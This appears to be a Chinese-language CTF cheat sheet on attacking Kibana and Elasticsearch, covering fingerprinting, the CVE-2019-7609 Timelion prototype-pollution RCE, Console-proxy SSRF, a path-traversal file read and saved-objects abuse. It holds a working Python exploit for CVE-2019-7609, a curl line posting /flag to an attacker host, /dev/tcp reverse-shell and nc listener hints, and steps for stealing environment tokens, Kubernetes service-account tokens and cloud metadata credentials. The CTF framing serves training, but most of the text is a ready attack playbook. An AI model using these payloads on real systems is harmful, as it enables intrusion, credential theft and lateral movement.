---
title: "CTF Web - Kibana 未授权与原型链污染"
categories: ["web"]
topics:
  - "Kibana 版本指纹与 5601/9200 端点判读"
  - "CVE-2019-7609 Timelion 原型链污染到 Node 命令执行"
  - "Console 代理 SSRF 与历史版本任意文件读取"
  - "Spaces/RBAC 权限模型与 saved objects API 滥用"
  - "kibana.yml 凭据泄露到 Elasticsearch 横向"
signals:
  - "响应头出现 kbn-name: kibana 与 kbn-version: 6.5.4"
  - "5601 端口 /api/status 返回 version.number 与 status.overall.state"
  - "POST 返回 403 且 body 含 Request must contain a kbn-xsrf header"
  - "/app/timelion 返回 200 且 /api/timelion/run 存在"
  - "Hapi 风格错误 JSON：{\"statusCode\":404,\"error\":\"Not Found\",\"message\":\"Not Found\"}"
  - "9200 根路径返回 tagline \"You Know, for Search\" 与 lucene_version"
  - "存在 .kibana / .kibana_1 索引，或 /api/saved_objects/_find 可访问"
load_when: "目标出现上述信号、需要判断利用路线时加载本文"
---

# CTF Web - Kibana 未授权与原型链污染

> **适用版本**：Kibana 5.6.x–8.x（CVE-2019-7609 仅影响 <5.6.15 与 <6.6.1；Timelion 在 8.0 移除）；Elasticsearch 6.x–8.x 的 REST 面
> **最后更新**：2026-12-13
> **覆盖**：版本指纹、Timelion 原型链 RCE、Console 代理 SSRF、saved objects 越权、kibana.yml 凭据、ES 侧联动
> **参考**：Elastic Kibana 官方文档、Elasticsearch REST API、NVD、vulhub、PortSwigger 原型链污染研究

**目录**

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 判读：看到这些特征就锁定 Kibana

- 看到 `kbn-name: kibana` 与 `kbn-version: 6.5.4` 同时出现，说明这是 Kibana 服务端亲自写的响应头（6.x–7.x 稳定保留），版本号可直接拿来对 CVE。
- 看到 `/api/status` 返回 `{"name","uuid","version":{"number"},"status":{"overall":{"state":"green"}}}`，说明 5601 不是反代首页，而是真的 Kibana；该接口在未开 xpack 时通常免认证。
- 看到 403 且 body 是 `Request must contain a kbn-xsrf header`，说明目标 ≥6.x 且启用了 CSRF 头校验，所有写请求必须带 `kbn-xsrf: true`，这不是 WAF。
- 看到 404 返回 `{"statusCode":404,"error":"Not Found","message":"Not Found"}` 这种 Hapi 风格 JSON，说明路由已被 Kibana 接管，而不是 nginx 默认页——同端口换服务时这一条最能分辨。
- 看到 `/app/timelion` 返回 200、`/api/timelion/run` 可用，说明版本 <8.0，优先评估 CVE-2019-7609；若 `/app/timelion` 是 404 而 `/app/kibana` 正常，基本可判 ≥8.0。
- 看到 `/app/kibana` 302 跳 `/login?next=%2Fapp%2Fkibana`，说明 `xpack.security.enabled: true` 且有表单登录，未授权面收窄，应转向弱口令、Console 代理、ES 直连三选一。
- 看到 `WWW-Authenticate: Basic realm="..."` 或 401 body 含 `[security_exception] missing authentication token for REST request`，说明是 ES/Kibana 的 security 插件在拒绝，凭据可能是 `elastic`/`changeme` 或 `kibana`/`kibana`。
- 看到 9200 根路径返回 `tagline: "You Know, for Search"` 与 `lucene_version`，说明 ES 直连可达；若同时 5601 有鉴权，直接绕开 Kibana 从数据面打。
- 看到 `_cat/indices` 输出里有 `.kibana`、`.kibana_1`、`.kibana_task_manager`，说明存在 saved objects 存储，flag 常被写进 `ctf`/`flag`/业务索引或以 dashboard 标题形式藏在对象里。
- 看到反代路径形如 `/kibana/api/status` 或 `/elk/...`，说明配置了 `server.basePath`，所有 API 都要带前缀，否则 404 会被误判成"没有该接口"。
- 看到 `server.basePath` 前缀下 `/app` 需要登录但 `/api` 可直通，说明反代只保护了前端路径，API 鉴权存在绕过面。

- 看到 `/app/management/security/roles` 能打开，说明当前身份带 `manage_security`，可直接改角色给自己堆权限，比找 RCE 稳。
- 看到 `/api/spaces/space` 返回 `[{"id":"default",...}]`，说明 7.x+ 且 space 面开放，跨 space 的对象可能越权可读。
- 看到响应里 `x-elastic-product: Elasticsearch`，说明请求已被转到 ES（Console 代理或直连），据此判断代理链是否打通。
- 看到 `/api/status` 的 `status.overall.state` 是 `red`，说明有未分配分片，`_bulk` 写入可能失败，别把"写不进去"当成权限问题。
- 看到 500 且 body 含 `Cannot read properties of undefined`，说明 saved object 结构被破坏，可作为"已经能写对象"的旁证。

### 决策：从信号到下一步

- 5601 可达且 `/api/status` 免认证、版本 <6.6.1 → 直接打 Timelion 原型链，别在登录页浪费时间。
- 5601 需要登录但 9200 未授权 → 先做 ES 数据面（`_cat/indices`、全索引搜 `flag`），Kibana 只在需要 saved objects 时才碰。
- 5601 需要登录且 9200 也被 security 保护 → 试默认口令与 `kibana.yml` 泄露，再退到 Console 代理 SSRF。
- 版本 ≥6.6.1 但 Console 路由存在 → 评估 `/api/console/proxy` 的越权与 SSRF，而不是硬找 Timelion 的替代。
- 5601 打不开 → 先确认是否只监听容器内网、是否有 8080/8000 的反代，再用 `kbn-name` 头在其它端口做指纹匹配。
- 拿到任一处命令执行但无回连 → 改为写静态目录（`/usr/share/kibana/plugins/<x>/`）后 GET 读取，或把结果塞进 ES 索引再用 `_search` 捞。
- 只拿到 saved objects 读权限 → 先 `_find` 全类型列举，再 `_import` 覆盖对象做持久化，而不是直接找 RCE。

- 能打开 `/app/management/security/roles` → 先看自己的角色能否被修改，提权路径比 RCE 更短。
- 只有 saved objects 写权限 → 用 `_import` 覆盖 dashboard 的 `references`，把受害者引到可控外部 URL（配合钓鱼或 SSRF）。
- 版本与行为冲突且 console 可用 → 以 console 代理的回显为准，它能直接告诉你后端 ES 的真实版本。

### 补测清单（按序执行，命中即止）

1. `curl -s -D- http://T:5601/api/status`，取 `kbn-version` 与 `version.number`，两者不一致时以 body 为准。
2. `curl -s -o /dev/null -w '%{http_code}' http://T:5601/app/timelion`，200 才考虑 CVE-2019-7609。
3. `curl -s -X POST http://T:5601/api/console/proxy?path=_cat/indices\&method=GET -H 'kbn-xsrf: true'`，看是否代理成功。
4. `curl -s 'http://T:5601/api/saved_objects/_find?type=index-pattern&per_page=100'`，判断对象面是否可读。
5. `curl -s http://T:9200/`、`curl -s http://T:9200/_cat/indices?v`，判断 ES 是否未授权。
6. `curl -s -o /dev/null -w '%{http_code}' http://T:5601/api/console/api_server?sense_version=@@SENSE_VERSION\&apis=../../../../../../../etc/passwd`，命中即历史 LFI。

## 核心知识点

### 1. 端点与版本指纹

- `kbn-name` 在 6.x–8.x 都会写，`kbn-version` 在 8.x 仍存在但常被反代/CDN 覆盖，只能作为辅助判据。
- `/api/status` 是唯一同时给 `version.number`、`build_hash`、`status.overall.state` 的免认证接口，优先用它。
- 路由世代：6.x 是 `/app/kibana#/discover` 这类 hash 路由；7.x 引入 `/app/...` 与 `/api/saved_objects`；8.x 增加 `/internal/...` 内部 API（需要 `kbn-xsrf` + 会话）。
- Hapi 的错误体固定为 `statusCode/error/message` 三键；Kibana 8.x 起部分接口改用 `{"statusCode":...,"error":"Bad Request","message":"..."}` 但仍是 Hapi 形状。
- 静态资源探针：`/bundles/...`、`/ui/favicons/favicon.ico`、`/app/home`，任一 200 说明前端包完整，可以按版本加载对应 dev_tools 路由。
- `xpack` 开启后，`/api/status` 仍可能免认证（`xpack.security.authc.providers` 配置决定），不要看到 200 就认为无鉴权。
- 判断反代前缀：对比 `Location` 头里的绝对路径，多数反代会把 `server.basePath` 写进跳转，`/kibana/login` 即前缀是 `/kibana`。
- ES 侧指纹：`GET /` 的 `version.number` + `tagline`；`GET /_cluster/health` 的 `status`；`GET /_nodes` 的 `jvm.version` 与 `plugins`。
- 端口的三角关系：5601（Kibana）、9200（ES HTTP）、9300（ES transport）通常同机，扫一个就够推断另外两个。

### 2. CVE-2019-7609：Timelion 原型链到命令执行

- 影响范围：Kibana <5.6.15 与 <6.6.1；利用入口是 `/api/timelion/run`（前端对应 `/app/timelion`）。
- 根因：Timelion 表达式在服务端由 JS 求值，`.props()` 接收对象并对 `label` 做属性合并，早期实现对 `__proto__` 未做过滤，导致污染 `Object.prototype`。
- 定式 payload 分两步：先污染 `label.__proto__.env.AAAA` 写入一段 JS，再把 `label.__proto__.env.NODE_OPTIONS` 设为 `--require /proc/self/environ`。
- 为什么能执行：Node 读取 `/proc/self/environ` 时，环境块是 `KEY=VALUE\0` 拼接；`AAAA=<js>` 这一段在 NUL 截断后被当成合法 JS 语句执行，`//` 负责注释掉残余。
- 触发时机：污染完成后，Kibana 进程内任意一次 `child_process` 派生（内部调用或容器重启后的子进程）都会加载 `NODE_OPTIONS` 并执行。
- 无回连时的改写：把 `exec("bash -i >& /dev/tcp/...")` 换成 `exec("cat /flag > /usr/share/kibana/plugins/x/flag.txt")`，再从 `/plugins/x/flag.txt` 静态路径取回。
- 失败判定：请求 200 但 `/tmp` 无文件、进程未重启、静态目录无写入，三者都不满足时不要宣称 RCE 成功。
- 版本边界：6.6.1 的修复是禁止 `props()` 写入 `__proto__` 并在 Timelion 侧做 schema 校验；7.x 仍保留 Timelion 但逐步迁入 Visualize；8.0 直接移除。

### 3. Console 代理与 SSRF

- 端点是 `POST /api/console/proxy?path=<es_path>&method=<GET|POST|PUT|DELETE>`，必须带 `kbn-xsrf: true` 与 `Content-Type: application/json`。
- 语义是"以 Kibana 进程的 ES 客户端身份发请求"，因此会继承 `elasticsearch.username/password`、`serviceAccountToken` 或 mTLS 凭据，绕过 ES 侧只对 Kibana 放行的网络 ACL。
- 高价值 path：`_cat/indices?v`、`_search`、`_bulk`、`_nodes`、`_cat/indices/.kibana*`。
- `path` 做字符串拼接的实现（早期版本）可用 `../` 或 `//host/` 跳出 ES 前缀；能否成功强依赖版本与反代，务必先打 `_cat/indices` 验证代理语义再尝试越界。
- 若 8.x 报 `404` 但 `/api/status` 正常，说明 Console 路由改名或插件被禁用，转 `/internal/...` 与 `_find` 面。
- 该接口同样可用来写数据：`method=POST` + `path=flag/doc` + body 即可落一条文档，CTF 中可作带外回显通道。
- 与未授权 ES 的区别：Console 代理只有 ES 权限，不给你 Kibana 的管理员会话；要改 Kibana 配置仍需 RCE 或 saved objects 写权限。

### 4. 权限模型：Spaces、RBAC 与 saved objects

- Spaces 路由 `/s/<space_id>/app/...`，默认 space 是 `default`；对象可存在于多空间，返回体里看 `namespaces` 字段。
- 7.x+ 使用 `/api/saved_objects/_find?type=<type>&per_page=100` 列举，`type` 常见有 `index-pattern`、`dashboard`、`visualization`、`search`、`config`。
- 未授权响应是 `{"statusCode":401,"error":"Unauthorized","message":"[security_exception] ..."}`；若 body 变成 HTML 或 nginx 401，说明请求根本没进 Kibana。
- `_import` 接受 ndjson，可带 `references` 重建对象依赖，是覆盖 index-pattern（把 `title` 指向任意索引）最简单的方式。
- RBAC 的内置角色：`kibana_user`（读）、`kibana_admin`（管）、`viewer`；自定义 role 的 `kibana` 段分 `all`/`read` 与按 space 的 `spaces[]`。
- API key：`POST /api/security/api_key` 需要 `manage_api_key`，返回的 `encoded` 是 `id:api_key` 的 base64，可直接当 `Authorization: ApiKey <encoded>` 用。
- `.kibana` 系列索引是对象存储本体，拿到 ES 读写后可以完全绕过 Kibana 的 RBAC——这是 CTF 里最省事的越权路径。
- 对象里的 `attributes` 常塞业务数据：dashboard 的 `title`、`description`，index-pattern 的 `fields`，`config` 的 `defaultIndex`。

### 5. kibana.yml 与凭据外带

- 常见路径：容器 `/usr/share/kibana/config/kibana.yml`，deb/rpm `/etc/kibana/kibana.yml`，官方 Docker 镜像还会读 `KIBANA_*` 环境变量覆盖。
- 关键字段：`server.host`、`server.basePath`、`elasticsearch.hosts`、`elasticsearch.username`、`elasticsearch.password`、`elasticsearch.serviceAccountToken`、`xpack.security.encryptionKey`、`xpack.reporting.encryptionKey`。
- `xpack.security.encryptionKey` 用于加密 saved object 中的敏感字段与会话；泄露后配合 `encryptedSavedObjects` 可离线解密。
- 读 yml 的入口：历史版本 Console 的 `api_server?apis=../../` 文件读、任意命令执行、或 ES 快照/路径穿越；版本越新越依赖 RCE。
- 环境变量面：容器里 `ELASTICSEARCH_PASSWORD`、`ELASTICSEARCH_SERVICEACCOUNTTOKEN` 常以明文存在 `/proc/self/environ`，拿到命令执行后第一件事就是读它。
- `xpack.reporting` 会拉起 Chromium 生成 PDF/PNG，历史上既是 SSRF 面也是文件读面，和"无头浏览器渲染型 SSRF"一篇互为补充，本篇不展开。

```yaml
# /usr/share/kibana/config/kibana.yml 关键字段（容器镜像路径）
server.host: "0.0.0.0"
server.basePath: "/kibana"           # 反代前缀，所有路由都要带
server.rewriteBasePath: true
elasticsearch.hosts: ["http://es:9200"]
elasticsearch.username: "kibana_system"
elasticsearch.password: "changeme"    # 弱口令题的高频来源
xpack.security.encryptionKey: "<32 字符以上>"
xpack.reporting.encryptionKey: "<32 字符以上>"
```

### 6. 与 Elasticsearch 的联动面

- Painless 脚本默认只允许白名单类，`script_fields`、`runtime_mappings` 不能直接 RCE；不要把它当 Groovy 用（细节见 Painless 专篇）。
- 未授权 ES 的 `_bulk` 可写任意索引，`_delete_by_query` 可清数据，CTF 中用于伪造回显或制造"flag 已写入"的假象。
- `_nodes`、`_cat/plugins`、`_cat/indices?v` 三连可快速摸清路径、JVM 版本与索引命名规律。
- 全索引搜 flag：`GET /_search?q=flag&size=50`，或对每个索引 `_search`，比逐个翻 Kibana 对象快得多。
- `_search` 的 `hits.hits[]._source` 是原始文档，`_source` 被禁用时退回 `fields` 或 `docvalue_fields`。
- 快照仓库 `_snapshot` 若配置了 `path.repo`，可尝试 `PUT _snapshot/x` 指向容器路径，属于"读文件"的替代路线（版本/权限相关）。

### 7. 反代、容器与部署形态

- 官方 Docker 镜像把 Kibana 放 `/usr/share/kibana`，配置在 `config/kibana.yml`，日志在 `logs/`，`KIBANA_*` 环境变量优先级高于配置文件。
- 6.x 的 `server.host` 默认是 `localhost`，只在容器内可见；"5601 打不开"多数是绑定问题，而不是防火墙。
- 常见组合是 nginx `auth_basic` + `proxy_pass` 只保护 `/app` 前缀，Kibana 自己的 `xpack` 登录再叠一层，两层鉴权常出现只保护前端的错配。
- `server.basePath` 必须与 `server.rewriteBasePath` 成对设置，否则跳转与静态资源 404——这一对配置是判断前缀的可靠信号。
- 容器内进程通常以 uid 1000 的 `kibana` 用户运行，写 `/usr/share/kibana/plugins` 可能需要组权限，`/tmp` 一定可写。
- 同机部署时 ES 常监听 `localhost:9200` 且关闭 security，此时 `elasticsearch.username` 为空，Console 代理天然免认证。
- K8s/Helm 部署下 service 名常为 `kibana`、端口 5601，Ingress 可能挂在根路径，此时 `basePath` 为空但外部路径带前缀。
- 判断真实前缀：同时请求 `/api/status` 与 `/<前缀>/api/status`，返回 Hapi JSON 的那个才是真正入口。
- 官方镜像的 entrypoint 是 `/usr/local/bin/kibana-docker`，容器内 `bash` 可能存在但 `curl` 常缺失，外带要换成 `/dev/tcp`。

| 场景 | 判据 | 动作 |
| --- | --- | --- |
| 版本 <6.6.1 且 5601 免认证 | `/app/timelion` 200 | 直接打 Timelion 原型链 |
| 版本 ≥6.6.1，Console 可用 | `/api/console/proxy?path=_cat/indices` 200 | 以 Kibana 身份读写 ES |
| 5601 有登录、9200 未授权 | 9200 根路径 200 且有 tagline | 放弃 Kibana，走 ES 数据面 |
| 两者都有鉴权 | 401 body 含 `security_exception` | 弱口令 + yml 泄露 + 反代绕过 |
| 有命令执行但无回连 | 无出网、无 nc | 写静态目录再 GET，或写入 ES 索引 |

```bash
# 三步确认目标是不是 Kibana、是什么版本、有没有 Timelion
curl -s -D- http://T:5601/api/status -o /tmp/s.json | grep -i '^kbn-'
jq -r '.version.number, .status.overall.state' /tmp/s.json
curl -s -o /dev/null -w 'timelion=%{http_code}\n' http://T:5601/app/timelion

# Console 代理验证：成功则说明拿到了 Kibana 的 ES 身份
curl -s -X POST 'http://T:5601/api/console/proxy?path=_cat/indices%3Fv&method=GET' \
  -H 'kbn-xsrf: true' -H 'Content-Type: application/json'
```

```json
// POST /api/timelion/run 的最小 body（sheet 里放污染表达式）
{"sheet":[".es(*)"],"time":{"from":"now-1y","to":"now","interval":"1d"}}
```

## 攻击链与解题流程

### Step 1 端口三角与指纹确认

**目的**：确认 5601 是 Kibana 本体、9200 是否裸奔，拿到可靠的版本号。
**命令**：`curl -s -D- http://T:5601/api/status | tee /tmp/k.txt; curl -s http://T:9200/ | jq -r '.version.number, .tagline'`
**失败分支**：`/api/status` 404 时用 `ffuf -u http://T/FUZZ/api/status -w <前缀字典>` 找 basePath；5601 完全不通就用 `nmap -p9200,9300 -sV --script http-title` 反推，Kibana 可能只绑在容器内网，需先拿 SSRF 或容器内立足点。

### Step 2 版本比对与打点选择

**目的**：把版本落到具体 CVE 区间，决定打 Timelion、Console 还是数据面。
**命令**：`v=$(curl -s http://T:5601/api/status | jq -r .version.number); echo "$v" | awk -F. '{print ($1<6||($1==6&&$2<6))?"timelion":"console"}'`
**失败分支**：镜像被改过、`version.number` 与 `kbn-version` 冲突时改用行为判据——`/api/saved_objects/_find` 存在即 ≥6.5，`/internal/security/me` 存在即 7.10+，`/app/timelion` 404 即 8.x；三条任一成立就按对应世代选路。

### Step 3 获取可信执行入口

**目的**：在"未授权 / 弱口令 / 代理"三种情况下拿到能发命令或能读数据的入口。
**命令**：`curl -s -u elastic:changeme http://T:5601/api/status; curl -s -u kibana:kibana http://T:5601/api/saved_objects/_find?type=config`
**失败分支**：弱口令全灭且登录页有验证码 → 转 Console 代理（Step 4 的 ES 子路线）；Console 也被禁 → 找同机的 9300/其它反代，或用 `kbn-xsrf` 缺失导致的 CSRF 面配合钓鱼页面（需交互，CTF 少见）。

### Step 4 命令执行或数据外带

**目的**：把入口换成 flag——优先命令执行，退而求其次全索引搜索。
**命令**：`curl -s -X POST http://T:9200/_search?size=50 -H 'Content-Type: application/json' -d '{"query":{"query_string":{"query":"flag"}}}'`
**失败分支**：ES 搜不到就走 Timelion 污染写文件；写文件失败则用 `exec("curl -d @/flag http://LHOST/")` 型外带；出网也被封时把 `id`/`cat /flag` 的结果 `exec` 进 `SERVER` 变量的临时索引，再用 `_search` 读回——全程只用 9200 一条通道。

### Step 5 落地、凭据与横向

**目的**：稳住访问、拿 Kibana 的连接凭据、判断能否进内网。
**命令**：`curl -s -X POST http://T:9200/flag/_doc -H 'Content-Type: application/json' -d '{"v":"ok"}'` 验证写通道；`cat /proc/self/environ | tr '\0' '\n' | grep -iE 'elastic|aws|token'`
**失败分支**：容器内无 `bash` 就把 payload 换成 `sh -c`；无 `curl` 用 `/dev/tcp` 或 `wget`；K8s 环境读 `/var/run/secrets/kubernetes.io/serviceaccount/token` 后打 API Server 列 secret；云主机读 `http://169.254.169.254/latest/meta-data/iam/security-credentials/` 拿临时凭据横向到对象存储找 flag。

## 常见变体与绕过

- **污染目标换成 `constructor.prototype`**：部分 lodash 版本只拦 `__proto__` 字面量；判据是 `label.constructor.prototype.env` 生效而 `__proto__` 版本 500。
- **Timelion 参数注入**：表达式里 `.es(q=...)` 直接拼查询串，可注入 ES 查询；判据是响应里出现被注入的 aggregation 字段。
- **Console 代理越界**：`path=../` 或 `path=//other-host/` 打到反代后的非 ES 服务；判据是返回体不是 ES JSON 而是别的服务的 banner。
- **未授权 ES 直连**：9200 无鉴权时完全绕开 Kibana；判据是 `_cat/indices` 返回纯文本表格而非 401 JSON。
- **Spaces 路径越权**：反代只校验 `/app`，`/s/<space>/api/...` 直通；判据是带 space 前缀的 API 返回 200 而无前缀返回 401。
- **saved objects 覆盖**：`_import` 写入同名 `index-pattern`，把默认索引指向攻击者可控索引；判据是 `/app/discover` 首次加载即报 `no such index`。
- **basePath 鉴权错配**：nginx 只对 `/app` 做 auth_basic；判据是 `curl /api/status` 200 而 `/app/kibana` 401。
- **8.x `/internal/` 面**：`/internal/security/me`、`/internal/saved_objects/...` 在部分配置下鉴权缺失；判据是未带 cookie 返回 200 且 body 含 `username`。
- **Reporting 的 Chromium 面**：report 生成会把 URL 交给无头浏览器；判据是提交 `file:///etc/passwd` 或内网地址后 PDF 里有内容/超时差异。
- **历史文件读取**：`/api/console/api_server?sense_version=@@SENSE_VERSION&apis=../../../../../../../etc/passwd` 在 5.6.13/6.4.3 之前的版本可用；判据是返回体首行出现 `root:x:0:0`。
- **Dashboard XSS**：对象标题/描述在 canvas 渲染时未转义；判据是访问 dashboard 时弹窗或发起外部请求。
- **CSRF 头降级**：部分反代把 `kbn-xsrf` 从校验中剥离；判据是无该头的 `POST /api/saved_objects` 返回 200。
- **`_find` 的查询串注入**：`search` 参数进入 Lucene 语法；判据是带 `*` 的查询让返回条数明显变化。
- **`_import` 的冲突策略**：`overwrite=true` 与 `createNewCopies` 组合可绕过只读对象；判据是导入后 `updated_at` 变化而 `id` 不变。
- **Timelion 换行注入**：表达式里用 `%0a` 拆语句，绕过按行匹配的 WAF；判据是同一 payload 加换行后从 403 变 200。

## 工具与脚本模板

- `curl -s -D-`：读响应头拿 `kbn-name`/`kbn-version`，配合 `-o` 分离 body。
- `jq`：解析 `/api/status` 与 `_search` 结果，`jq -r '.hits.hits[]._source'` 直出文档。
- `nmap -p5601,9200,9300 --script http-title,http-headers`：先确认服务归属再谈利用。
- `ffuf -u http://T/FUZZ/api/status -w <前缀字典>`：找 `server.basePath` 前缀，`FUZZ` 常填 `kibana`/`elk`/`es`。
- `nuclei -t http/cves/2019/CVE-2019-7609.yaml`：模板直接打 Timelion，适合批量确认。
- vulhub 的 `kibana/CVE-2019-7609`：`docker compose up -d` 起本地靶场验证 payload 与版本边界。
- Metasploit：`search kibana` 可见社区模块，注意默认 payload 需换 `cmd/unix` 才稳定。
- `elasticsearch-py` 或直接 `curl`：`_bulk` 批量写、`_search` 批量读，写脚本时优先用 `curl`，少一层依赖。
- Burp Repeater：手工改 `kbn-xsrf`、`path`、`sheet`，比脚本快。
- `nc -lvnp 4444`：Timelion 反弹 shell 的监听端，配合 `sh -c` 而非 `bash`。
- `docker`：本地复现镜像 `docker.elastic.co/kibana/kibana:6.5.4`，注意 6.x 需要 `ELASTICSEARCH_HOSTS`。

```python
#!/usr/bin/env python3
# 依赖: requests  (pip install requests)
import sys, json, requests

base = sys.argv[1].rstrip('/')
s = requests.Session()
st = s.get(f'{base}/api/status', timeout=5)
print('version =', st.json().get('version', {}).get('number'), '| kbn-version =', st.headers.get('kbn-version'))

js = 'require("child_process").exec("id > /tmp/pwned")'
p = (".es(*).props(label.__proto__.env.AAAA='%s//')"
     ".props(label.__proto__.env.NODE_OPTIONS='--require /proc/self/environ')") % js
r = s.post(f'{base}/api/timelion/run',
           headers={'kbn-xsrf': 'true', 'Content-Type': 'application/json'},
           data=json.dumps({'sheet': [p], 'time': {'from': 'now-1y', 'to': 'now'}}), timeout=8)
print(r.status_code, r.text[:200])
```

## 易错点与验证

| 现象 | 原因 | 对策 |
| --- | --- | --- |
| 403 `Request must contain a kbn-xsrf header` | 写请求缺头，不是权限问题 | 所有非 GET 加 `-H 'kbn-xsrf: true'` |
| `/api/timelion/run` 404 但 `/app/timelion` 正常 | 7.x 路由改名或插件被禁用 | 先 `GET /api/timelion/run` 探方法，再按世代换路由 |
| payload 发出后 200 但无文件 | `.props()` 链在修复版失效，或未触发子进程 | 换 `constructor.prototype` 变体；用写静态目录验证而非 `/tmp` |
| 反弹 shell 不回连 | 容器无 `bash`、出网被 ACL 拦 | 改 `sh -c`、改 DNS/HTTP 外带、改写 ES 索引 |
| 版本判断与利用结果矛盾 | 反代覆盖 `kbn-version` 或镜像被改 | 用 `/api/saved_objects`、`/internal`、`/app/timelion` 行为三重判据 |
| `_cat/indices` 为空或 404 | `.kibana` 索引名带 space 前缀或权限受限 | 先 `_cat/indices?v` 列全量，再按真实索引名查 |
| 把 401 HTML 当 security 拒绝 | 请求没进 Kibana，是 nginx/反代在拦 | 看 body 是否 Hapi JSON，再看 `kbn-name` 头是否存在 |

- 验证：`/api/status` 的 `version.number` 与 `kbn-version` 连续两次请求一致，才算指纹确认，单次可能是缓存页。
- 验证：payload 后用第二条通道（静态目录或 ES 索引）读回 `id` 输出，才算命令执行成功；请求 200 不算。
- 验证：`_cat/indices` 能列出业务索引名，才算数据面可达；只有 `.kibana` 说明只是空装着。
- 验证：401 body 是 `[security_exception]` 而非 `<html>`，才算 xpack 在拦；否则是反代或 WAF。
- 验证：回连 shell 的 `hostname`/`cat /etc/hostname` 与目标容器一致，才算落地到正确容器。
- 验证：`_import` 后重新 `_find` 能看到修改过的 `title`，才算写入生效。

## 进阶方向

- 8.x `/internal/*` 的鉴权矩阵：逐个枚举路由，找出只校验 `kbn-xsrf` 不校验会话的端点，用无 cookie 请求验证。
- `encryptedSavedObjects` 离线解密：拿到 `xpack.security.encryptionKey` 后，按 AAD/IV 结构复现解密流程，验证能否读出已保存的 ES 凭据。
- 反代 + `server.basePath` 的鉴权错配：搭 nginx 只保护 `/app` 的靶场，验证 `/api`、`/internal`、`/s/<space>/api` 的三种行为。
- ES 快照与 `path.repo`：验证在仅有 ES 权限时能否用快照仓库读写容器文件系统，作为 RCE 的替代。
- Timelion 移除后的等价表达式面：Canvas 的 `essql`/`fetch` 函数是否存在注入，需在 7.17 靶场实测并对比 8.x。
- 检测侧：开启 `xpack.security.audit.enabled`，从 `audit.log` 的 `event.action` 反推攻击链，适合"给日志找攻击路径"的题。
- 与 Painless 的边界：明确 Kibana 侧只能拿到 ES 身份，验证 Painless 白名单在目标版本是否被放宽（历史上有个别版本允许 `execute` 类）。

- 验证 `_find` 的 `filter` 能否读到其它 space 的对象：构造 `namespaces` 条件做跨 space 查询，确认 7.x 的隔离边界。
- 验证 `kbn-xsrf` 是否只对 Cookie 会话生效：用 API key 认证时去掉该头，观察是否仍返回 200。
- 验证 Canvas 的 `essql`/`fetch` 函数是否存在表达式注入：填自定义 URL 观察是否发起外连，作为 Timelion 移除后的替代面。

## 参考来源

- Elastic Kibana 官方文档：https://www.elastic.co/guide/en/kibana/current/index.html （访问于 2026-12-13）
- Elasticsearch REST API 参考：https://www.elastic.co/guide/en/elasticsearch/reference/current/rest-apis.html （访问于 2026-12-13）
- Elasticsearch Painless 语言指南：https://www.elastic.co/guide/en/elasticsearch/painless/current/index.html （访问于 2026-12-13）
- NVD：CVE-2019-7609（Timelion 原型链 RCE）：https://nvd.nist.gov/vuln/detail/CVE-2019-7609 （访问于 2026-12-13）
- NVD：CVE-2018-17246（Console 本地文件包含）：https://nvd.nist.gov/vuln/detail/CVE-2018-17246 （访问于 2026-12-13）
- vulhub 靶场仓库（含 `kibana/CVE-2019-7609`）：https://github.com/vulhub/vulhub （访问于 2026-12-13）
- PortSwigger：Prototype pollution：https://portswigger.net/web-security/prototype-pollution （访问于 2026-12-13）
- Elastic Kibana 源码仓库：https://github.com/elastic/kibana （访问于 2026-12-13）
- Elastic Security Labs（漏洞与分析文章）：https://www.elastic.co/security-labs （访问于 2026-12-13）
